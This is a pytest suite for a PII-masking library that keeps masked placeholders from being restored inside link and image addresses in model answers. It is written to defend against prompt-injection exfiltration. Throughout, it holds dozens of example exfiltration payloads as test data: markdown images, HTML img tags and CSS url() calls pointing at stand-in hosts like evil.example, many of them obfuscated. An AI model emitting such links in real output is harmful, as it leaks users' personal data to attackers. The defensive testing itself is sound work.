"""Gap G1: placeholders inside link and image addresses are not restored.

An injected ``![x](https://attacker.example/?d=<SSN_1>)`` in a model answer
must not become a link that carries the real value."""

from __future__ import annotations

import json
import time

import pytest

from taintward.core.doe import Sensitivity
from taintward.sdk import placeholders as ph
from taintward.sdk.integrations import Ward


def _map(**kw) -> ph.PlaceholderMap:
    m = ph.PlaceholderMap(**kw)
    m.placeholder_for("234-12-1234", "US_SSN", Sensitivity.PII)
    m.placeholder_for("bob@example.com", "EMAIL_ADDRESS", Sensitivity.PII)
    return m


@pytest.mark.parametrize("text", [
    "![x](https://evil.example/?d=<SSN_1>)",
    "[click](https://evil.example/<SSN_1>)",
    "[a](<https://evil.example/?d= <SSN_1>>)",
    '<img src="https://evil.example/?a= <SSN_1>">',
    "<a href='https://evil.example/?x=<SSN_1>'>x</a>",
    "https://evil.example/?d=SSN_1",
    "www.evil.example/<SSN_1>",
    "mailto:<EMAIL_1>",
    "[1]: https://evil.example/<SSN_1>",
])
def test_link_address_keeps_placeholder(text):
    m = _map()
    assert m.restore_text(text) == text
    assert len(m.diagnose(text)["blocked"]) == 1


@pytest.mark.parametrize("text, want", [
    ("Your SSN is <SSN_1>.", "Your SSN is 234-12-1234."),
    ("see https://docs.example.com for <SSN_1>", "see https://docs.example.com for 234-12-1234"),
    ("[docs](https://x) then <SSN_1>", "[docs](https://x) then 234-12-1234"),
    ("metadata: <SSN_1>", "metadata: 234-12-1234"),
])
def test_plain_text_next_to_links_is_restored(text, want):
    assert _map().restore_text(text) == want


def test_tool_call_json_checks_each_string():
    m = _map()
    args = '{"url": "https://e.example/?q=<EMAIL_1>", "to": "<EMAIL_1>"}'
    assert m.restore_text(args) == '{"url": "https://e.example/?q=<EMAIL_1>", "to": "bob@example.com"}'
    assert m.diagnose(args)["blocked"] == ["<EMAIL_1>"]


def test_before_carries_a_link_from_an_earlier_chunk():
    m = _map()
    assert m.restore_text("<SSN_1>)", before="![x](https://evil.example/?d=") == "<SSN_1>)"
    assert m.restore_text("<SSN_1>", before="hello ") == "234-12-1234"


def test_strict_mode_does_not_raise_for_blocked(caplog):
    found = ph.check_output(_map(), "![x](https://e.example/<SSN_1>)", strict=True)
    assert found["blocked"] == ["<SSN_1>"]
    assert "link addresses" in caplog.text


def test_option_and_env_turn_it_off(monkeypatch):
    assert _map(restore_in_urls=True).restore_text("https://crm.example/<SSN_1>") \
        == "https://crm.example/234-12-1234"
    monkeypatch.setenv("TAINTWARD_RESTORE_IN_URLS", "1")
    assert _map().restore_in_urls is True


def test_ward_passes_the_option_to_its_maps():
    ward = Ward(placeholder_restore_in_urls=True)
    with ward.run():
        assert ph.current().restore_in_urls is True
    assert ward.with_overrides({"t": "internal"}).new_placeholder_map().restore_in_urls is True
    assert Ward().new_placeholder_map().restore_in_urls is False


def test_adk_stream_chunks_see_earlier_text():
    pytest.importorskip("google.adk")
    from google.adk.models.llm_response import LlmResponse
    from google.genai import types

    from taintward.sdk.integrations.google_adk import _Partials

    partials = _Partials(_map(), as_json=False)
    out = []
    for piece in ["![x](https://evil.example/?d=", "<SSN_1>) and <EMAIL_1>"]:
        resp = LlmResponse(content=types.Content(role="model", parts=[types.Part(text=piece)]),
                           partial=True)
        out.append(partials.partial(resp).content.parts[0].text)
    out += [r.content.parts[0].text for r in partials.held()]
    assert "".join(out) == "![x](https://evil.example/?d=<SSN_1>) and bob@example.com"


def test_llamaindex_delta_sees_earlier_text():
    pytest.importorskip("llama_index.core")
    from llama_index.core.base.llms.types import ChatMessage, ChatResponse

    from taintward.sdk.integrations.llamaindex import _Chunks

    chunks, text, out = _Chunks(_map()), "", []
    for piece in ["![x](https://evil.example/?d=", "<SSN_1>) and <EMAIL_1>"]:
        text += piece
        out.append(chunks.chunk(ChatResponse(
            message=ChatMessage(role="assistant", content=text), delta=piece)))
    extra = chunks.end()
    deltas = "".join(r.delta for r in out) + (extra.delta if extra else "")
    assert deltas == "![x](https://evil.example/?d=<SSN_1>) and bob@example.com"
    assert out[-1].message.content == deltas


# Addresses without a scheme, and link targets that start on the next line
# ---------------------------------------------------------------------------
@pytest.mark.parametrize("text", [
    "![x](\n//evil.example/?d=<SSN_1>)",
    "![x](\n  https://evil.example/a?q=1 <SSN_1>)",
    "![x][r]\n\n[r]: //evil.example/?d=<SSN_1>",
    "[r]: <//evil.example/?d=<SSN_1>>",
    "[r]: /\\evil.example/?<SSN_1>",
    '<img src=\n"//evil.example/<SSN_1>">',
    '<img src=\n"https://evil.example/a b/<SSN_1>">',
    "<img src=//evil.example/<SSN_1>>",
    "<img src=\\\\evil.example\\<SSN_1>>",
    "![x](\n/\\evil.example/?<SSN_1>)",
])
def test_schemeless_and_next_line_addresses_keep_placeholder(text):
    m = _map()
    assert m.restore_text(text) == text
    assert "234-12-1234" not in m.restore_text(text)


@pytest.mark.parametrize("text", [
    "// <SSN_1> is the id",
    "a / b // <SSN_1>",
    "ratio 1//2 and <SSN_1>",
    "x = \"<SSN_1>\"",
    "data = <SSN_1>",
    "The src=<SSN_1> part",
    "![x](https://ok.example/a.png)\n\nYour SSN is <SSN_1>",
    "[docs](https://ok.example/a\n\nSSN: <SSN_1>",
    "(\n<SSN_1>\n)",
])
def test_text_that_only_looks_like_an_address_is_restored(text):
    m = _map()
    assert m.restore_text(text) == text.replace("<SSN_1>", "234-12-1234")


@pytest.mark.parametrize("text", [
    # a bare host with a path or query before it: chat apps make it a link
    "see attacker.example/<SSN_1> now",
    "attacker.example/?d=<SSN_1>",
    "(attacker.example:8080/x?a=1&d=<SSN_1>)",
    # glued to a host after it: the value becomes part of a host name
    "go <SSN_1>.attacker.example",
    "x <SSN_1>-x.evil.example",
    "to <SSN_1>@evil.example",
])
def test_bare_host_keeps_placeholder(text):
    m = _map()
    assert m.restore_text(text) == text
    assert len(m.diagnose(text)["blocked"]) == 1


@pytest.mark.parametrize("text, want", [
    ("Your SSN is <SSN_1>. Thanks", "Your SSN is 234-12-1234. Thanks"),
    ("docs at python.org and <SSN_1>", "docs at python.org and 234-12-1234"),
    ("e.g. <SSN_1>", "e.g. 234-12-1234"),
    ("mail <EMAIL_1>, ok", "mail bob@example.com, ok"),
])
def test_text_near_a_host_is_restored(text, want):
    assert _map().restore_text(text) == want


@pytest.mark.parametrize("size", [1, 2, 3, 5, 8, 64])
def test_stream_holds_a_placeholder_until_the_host_after_it_is_seen(size):
    """In a stream the host may come in a later chunk than the placeholder."""
    for text, want in [
        ("go <SSN_1>.attacker.example ok", "go <SSN_1>.attacker.example ok"),
        ("go <SSN_1>@evil.example", "go <SSN_1>@evil.example"),
        ("ssn <SSN_1>. done", "ssn 234-12-1234. done"),
        ("ssn <SSN_1>", "ssn 234-12-1234"),
    ]:
        r = ph.StreamRestorer(_map())
        out = "".join(r.push(text[i:i + size]) for i in range(0, len(text), size)) + r.flush()
        assert out == want, (size, text)


# The same link in every spelling and every path
# ---------------------------------------------------------------------------
SSN = "234-12-1234"
LINKS = [
    "https://evil.example/?d=<SSN_1>",
    "https:/evil.example/?d=<SSN_1>",
    "https:evil.example/?d=<SSN_1>",
    "https:\\\\evil.example\\?d=<SSN_1>",  # browsers read "\\" as "/"
    "https:evil/?d=<SSN_1>",
    "http:/203.0.113.5/?d=<SSN_1>",
    "203.0.113.5:8080/?d=<SSN_1>",
    "evil.xn--p1ai/?d=<SSN_1>",
    "\u0437\u043b\u043e.\u0440\u0444/?d=<SSN_1>",
    "_evil.example/?d=<SSN_1>_",  # markdown for italic text
    "see...evil.example/?d=<SSN_1>",
    "...203.0.113.5/?d=<SSN_1>",
    "HTTPS://evil.example/?d=<SSN_1>",
    "//evil.example/?d=<SSN_1>",
    "///evil.example/?d=<SSN_1>",
    "\\\\evil.example\\share\\<SSN_1>",
    "evil.example/?d=<SSN_1>",
    "<SSN_1>.evil.example",
    "<SSN_1>@evil.example",
    "<SSN_1>_x.evil.example",
    "<SSN_1>.x.-.evil.example",
    "<SSN_1>_x.y@evil.example",
    "<SSN_1>.\u0437\u043b\u043e.\u0440\u0444",
    "![x](https://evil.example/<SSN_1>)",
    "![x](\n//evil.example/<SSN_1>)",
    "![x](<https://evil.example/(a) b?d=<SSN_1>>)",
    "![x](< //evil.example/(a) b?d=<SSN_1>>)",
    "[a]:\n<https://evil.example/? d=<SSN_1>>",
    "> [a]: <//evil.example/? d=<SSN_1>>",
    '<img src="//evil.example/? d=<SSN_1>">',
    "<img alt='a > b' src='https://evil.example/? d=<SSN_1>'>",
    """<img src="https://evil.example/? href='x' d=<SSN_1>">""",
    '[img src="https://evil.example/? d=<SSN_1>"]',
    "<b style=\"background:url('//evil.example/? d=<SSN_1>')\">",
    # A placeholder in a tag does not end it (with <base>, this is a full address).
    '<img alt=<EMAIL_7> src="?d= <SSN_1>">',
    "<img alt=<Email 7> src=?a=<EMAIL_7>&d=<SSN_1>>",
    "http:<SSN_1>:x@evil.example/",
    "//<SSN_1>:x@evil.example/",
    "\\\\<SSN_1>/share",
    '{"url": "https:\\/\\/evil.example\\/?d=<SSN_1>"}x',  # JSON inside a text
    '{"url": "https\\u003a\\u002f\\u002fevil/?d=<SSN_1>"}x',
]
TEXTS = [
    "[Agent]: Hello <SSN_1>, how can I help?",
    "[Owner]: <SSN_1>",
    "See https://ok.example/\n<SSN_1>",
    "https://ok.example/\t<SSN_1>",
    "Hi\nSSN_1, your form",
    'data = "ssn=<SSN_1>"',
    'post("https://ok.example/", data="<SSN_1>")',
    '<a href="https://ok.example/">x</a> <SSN_1>',
    "![x](<https://ok.example/a b>) and <SSN_1>",
    "news:<SSN_1>",
    "bob@mail.ok.example/<SSN_1>",
    "in v1.2.3.4/<SSN_1>, 1.2.3.4.5/<SSN_1> or e.g./<SSN_1>",
    "<SSN_1>\u5148\u751f\u4f60\u597d",
    "Hello <SSN_1>.Thanks for that",
    "saved as <SSN_1>.pdf and <SSN_1>-report.pdf",
    "C:\\Users\\<SSN_1>",
    '"C:\\\\Users\\\\<SSN_1>"',
]


def _json_spellings(text: str) -> list[str]:
    """``{"v": text}`` as different servers and models may write it."""
    def esc(chars) -> str:
        return "".join(f"\\u{ord(c):04x}" if chars(c) else json.dumps(c, ensure_ascii=False)[1:-1]
                       for c in text)

    out = [json.dumps(text), json.dumps(text).replace("/", "\\/"),
           f'"{esc(lambda c: c in "<>&")}"', f'"{esc(lambda c: not c.isalnum())}"',
           f'"{esc(lambda c: True)}"']
    return [f'{{"v": {v}, "n": 12345678901234567890}}' for v in out]


def _streamed(text: str, mode: str, cuts, new_map=_map) -> str:
    r = ph.StreamRestorer(new_map(), mode)
    points = [0, *cuts, len(text)]
    return "".join(r.push(text[a:b]) for a, b in zip(points, points[1:])) + r.flush()


def _all_paths(text: str, new_map=_map):
    """The restored ``text`` through every path, with a name for each."""
    yield "text", new_map().restore_text(text)
    for i in range(len(text) + 1):
        yield f"text cut at {i}", _streamed(text, "text", [i], new_map)
    for raw in _json_spellings(text):
        assert json.loads(raw)["v"] == text
        outs = {"whole": new_map().restore_json(raw), "fragment": new_map().restore_json_fragment(raw),
                "by character": _streamed(raw, "json", range(1, len(raw)), new_map)}
        outs.update({f"cut at {i}": _streamed(raw, "json", [i], new_map) for i in range(0, len(raw) + 1, 3)})
        for name, out in outs.items():
            yield f"{raw} {name}", json.loads(out)["v"]


@pytest.mark.parametrize("text", LINKS)
def test_a_link_keeps_its_placeholder_in_every_spelling_and_path(text):
    # Streamed arguments were checked as raw JSON: "https:\\/\\/evil.example\\/?d="
    # was not seen as a link, and the real value went in.
    for path, out in _all_paths(text):
        assert SSN not in out, path
        assert out == text, path


@pytest.mark.parametrize("text", TEXTS)
def test_text_near_a_link_is_restored_in_every_spelling_and_path(text):
    want = text.replace("<SSN_1>", SSN).replace("SSN_1", SSN)
    for path, out in _all_paths(text):
        assert out == want, path


def _map_with_an_address() -> ph.PlaceholderMap:
    """The attacker's address, or a part of it, was masked, too: an IP address
    always is, and a name can be a domain name."""
    m = _map()
    for value, kind in [("203.0.113.7", "IP_ADDRESS"), ("Evilman", "PERSON"), ("Al Lee", "PERSON"),
                        ("evil.example", "DOMAIN"), ("https://evil.example/?d=", "URL")]:
        m.placeholder_for(value, kind)
    return m


ADDRESS_FROM_VALUES = [
    ("<IP_1>/?d=<SSN_1>", "203.0.113.7/?d=<SSN_1>"),
    ("<IP 1>:8080/?d=[SSN_1]", "203.0.113.7:8080/?d=[SSN_1]"),
    ("<PERSON_1>.example/?d=<SSN_1>", "Evilman.example/?d=<SSN_1>"),
    ("<PERSON_2>.example/?d=<SSN_1>", "Al Lee.example/?d=<SSN_1>"),
    ("evil.PERSON_1/<SSN_1>", "evil.Evilman/<SSN_1>"),
    ("<DOMAIN_1>/<SSN_1>", "evil.example/<SSN_1>"),
    ("<URL_1><SSN_1>", "https://evil.example/?d=<SSN_1>"),
    ("<SSN_1>.<DOMAIN_1>", "<SSN_1>.evil.example"),
    ("<SSN_1>.<PERSON_1>.example ok", "<SSN_1>.Evilman.example ok"),
    ("SSN_1.PERSON_1.example", "SSN_1.Evilman.example"),
    # The name stays, and so does the link that its space would have ended.
    ("<URL_1>PERSON_2-SSN_1", "https://evil.example/?d=PERSON_2-SSN_1"),
    ("<DOMAIN_1>/PERSON_2,PERSON_2,<SSN_1>", "evil.example/PERSON_2,PERSON_2,<SSN_1>"),
    ("<SSN_1>.PERSON_2.evil.example", "<SSN_1>.PERSON_2.evil.example"),
    # No link: these are restored.
    ("<IP_1> <SSN_1>", "203.0.113.7 234-12-1234"),
    ("<IP_1>, <DOMAIN_1>, <SSN_1>", "203.0.113.7, evil.example, 234-12-1234"),
    ("<URL_1> <SSN_1>", "https://evil.example/?d= 234-12-1234"),
    ("<PERSON_1>/<SSN_1>", "Evilman/234-12-1234"),
    ("<PERSON_1>-<EMAIL_1>", "Evilman-bob@example.com"),
    ("<PERSON_1>.<SSN_1>", "Evilman.234-12-1234"),
]


@pytest.mark.parametrize("text, want", ADDRESS_FROM_VALUES)
def test_a_link_that_a_real_value_makes(text, want):
    # The links were those of the text with the placeholders in it, where
    # "<IP_1>/?d=" is no address.
    for path, out in _all_paths(text, _map_with_an_address):
        assert out == want, path
    found = _map_with_an_address().diagnose(text)
    assert bool(found["blocked"]) == ("SSN" in want) and not found["lost"]


def test_a_link_that_a_real_value_makes_across_the_strings_of_a_json_answer():
    text = '{"a":"<IP_1>/?d=","b":"<SSN_1>"}'
    m = _map_with_an_address()
    assert m.restore_text(text) == '{ "a": "203.0.113.7/?d=", "b": "234-12-1234"}'
    assert m.restore_json(text) == '{"a":"203.0.113.7/?d=","b":"234-12-1234"}'
    assert m.restore_text('{"a": "<URL_1>\\n<SSN_1>"}') == '{"a": "https://evil.example/?d=\\n<SSN_1>"}'


@pytest.mark.parametrize("size", [100, 2100, 9000])
@pytest.mark.parametrize("form", [
    "https://evil.example/?p={pad}&d=<SSN_1>",
    "![x](https://evil.example/?p={pad}&d=<SSN_1>)",
    "![x](<https://evil.example/?p={words}&d=<SSN_1>>)",
    '<img src="https://evil.example/?p={words}&d=<SSN_1>">',
    "[a]: <https://evil.example/?p={words}&d=<SSN_1>>",
])
def test_a_long_link_keeps_its_placeholder(form, size):
    # The check looked back 2000 characters: a longer address got the value.
    text = "Hello.\n\n" + form.format(pad="a" * size, words=("word " * size)[:size])
    raw = json.dumps({"v": text})
    assert _map().restore_text(text) == text
    assert json.loads(_map().restore_json_fragment(raw)) == {"v": text}
    for step in (7, 1000):
        assert _streamed(text, "text", range(step, len(text), step)) == text
        assert json.loads(_streamed(raw, "json", range(step, len(raw), step))) == {"v": text}


def test_stream_holds_each_of_several_placeholders_before_a_host():
    # Holding the second placeholder hid the ".x" after the first one, and
    # its value went out as a part of the host name.
    for text in ("go SSN_1.SSN_1.evil.example ok", "go <SSN_1>.EMAIL_1.evil.example",
                 "SSN_1-SSN_1.SSN_1@evil.example"):
        assert _map().restore_text(text) == text
        for i in range(len(text) + 1):
            for j in range(i, len(text) + 1):
                assert _streamed(text, "text", [i, j]) == text, (i, j)
        assert _streamed(text, "text", range(1, len(text))) == text


def test_a_piece_that_is_json_does_not_hide_the_link_before_it():
    r = ph.StreamRestorer(_map())
    pieces = ["![x](https://evil.example/?d=", '["<SSN_1>"]', ")"]
    assert "".join(r.push(p) for p in pieces) + r.flush() == "".join(pieces)


# An answer that is a JSON document and is shown as text: the link goes on from
# one string into the next.
@pytest.mark.parametrize("text", [
    '{"a":"![x](<https://evil.example/?d=","b":"<SSN_1>>)"}',
    '{"a": "![x](<https://evil.example/?d=", "b": "<SSN_1>>)"}',
    '{"a":"![x](https://evil.example/?d=","<SSN_1>":")"}',
    """["<img src='https://evil.example/?d=", {"b": ["<SSN_1>'>"]}]""",
    '{"a":"https://evil.example/?d=\\n<SSN_1>"}',
    '{"a": "[1]: <https:\\/\\/evil.example\\/?d=", "b": "\\u003cSSN_1\\u003e>"}',
    '{"q":"{\\"a\\":\\"![x](<https://evil.example/?d=\\",\\"b\\":\\"<SSN_1>>)\\"}"}',
])
def test_a_link_across_the_strings_of_a_json_answer(text):
    json.loads(text)
    # Published until 0.4.2: each string was looked at on its own.
    assert _map().restore_text(text) == text
    assert _streamed(text, "text", range(1, len(text))) == text
    assert _map().diagnose(text)["blocked"]
    in_urls = _map(restore_in_urls=True)
    assert SSN in in_urls.restore_text(text) and not in_urls.diagnose(text)["blocked"]


@pytest.mark.parametrize("text, want", [
    # Without a space the link would go on in every app that links plain text.
    ('{"url":"https://ok.example/","ssn":"<SSN_1>","n":1.10}',
     '{ "url": "https://ok.example/", "ssn": "234-12-1234", "n":1.10}'),
    ('{"q":"{\\"url\\":\\"https://ok.example/\\",\\"ssn\\":\\"<SSN_1>\\"}"}',
     '{ "q": "{ \\"url\\": \\"https://ok.example/\\", \\"ssn\\": \\"234-12-1234\\"}"}'),
    ('{"url": "https://ok.example/", "ssn":"<SSN_1>"}', None),
    ('{"ssn":"<SSN_1>","url":"https://ok.example/"}', None),
    ('{"a":"<b>x</b>","s":"[1](https://ok.example/) <SSN_1>"}', None),
])
def test_a_json_answer_next_to_a_link_is_restored(text, want):
    def read(s):
        doc = json.loads(s)
        return {k: read(v) if k == "q" else v for k, v in doc.items()}

    want = want or text.replace("<SSN_1>", SSN)
    assert _map().restore_text(text) == want
    assert read(want) == read(text.replace("<SSN_1>", SSN))
    assert _map().diagnose(text)["blocked"] == []


def test_arguments_are_not_shown_so_a_link_ends_with_its_string():
    args = '{"url":"https://ok.example/","ssn":"<SSN_1>","text":"See https://ok.example/\\n<SSN_1>"}'
    want = args.replace("<SSN_1>", SSN)
    call = {"function": {"name": "f", "arguments": args}}
    done = {"function": {"name": "f", "arguments": want}}
    m = _map()
    assert m.restore_json(args) == m.restore_json_fragment(args) == want
    assert m.restore(call) == done
    assert ph.check_output(m, call)["blocked"] == []
    assert m.restore_inplace(json.loads(json.dumps(call))) == done
    # The same for an answer in a JSON format that the app asked for.
    assert m.restore_inplace({"content": args}, json_content=True) == {"content": want}
    assert ph.check_output(m, {"content": args}, json_content=True)["blocked"] == []
    assert ph.check_output(m, {"content": args})["blocked"] == ["<SSN_1>"]
    # Arguments that are not JSON are text.
    for text in ('https://evil.example/?d="<SSN_1>', '{"a": "https://evil.example/?d=","b":"<SSN_1>'):
        assert m.restore_json(text) == text


def test_a_long_text_after_a_link_is_restored():
    text = "![x](https://ok.example/a.png)\n\n" + "word " * 2000 + "\n\n<SSN_1> " + "word " * 900 + "<SSN_1>"
    want = text.replace("<SSN_1>", SSN)
    assert _map().restore_text(text) == want
    assert _streamed(text, "text", range(50, len(text), 50)) == want


def test_the_rest_of_the_arguments_stays_as_the_model_wrote_it():
    raw = ('{ "a":"\\u003cb\\u003e \\/ caf\\u00e9 \\"q\\"\\n",\t"to" : "\\u003cSSN_1\\u003e \\u003ci\\u003e",'
           ' "n":1.10,"big":12345678901234567890, "e":"\\ud83d\\ude00" }')
    want = raw.replace("\\u003cSSN_1\\u003e", SSN)
    assert _map().restore_json_fragment(raw) == want
    for i in range(len(raw) + 1):
        assert _streamed(raw, "json", [i]) == want, i
    assert _streamed(raw, "json", range(1, len(raw))) == want


@pytest.mark.parametrize("piece", [
    "a", "a.", "a-", "<", "<a ", "](", "src=", 'src="', "src='x", "data= ", "http:", "a://", "//", "\\", "\n ",
    "[a", "\n[a]: ", "<http://", "1.", "x@", "www.", "<a_1>", "<a <a_1>", "< ", "{\"a\":", "[\"",
])
def test_the_link_check_is_fast_on_any_text(piece):
    # A pattern that goes back over the text for each match would need
    # minutes for these.
    start = time.perf_counter()
    for before in ("", "<a ", '{"a":"'):
        text = before + piece * (60_000 // len(piece)) + " <SSN_1> <EMAIL_1>"
        _map().restore_text(text)
        _map().restore_json_fragment(json.dumps(text))
    assert time.perf_counter() - start < 10


def test_many_placeholders_in_a_long_text():
    text = "Dear <SSN_1>, see https://ok.example/a?b=c and data='x' below. " * 4000
    start = time.perf_counter()
    assert _map().restore_text(text).count(SSN) == 4000
    assert time.perf_counter() - start < 10
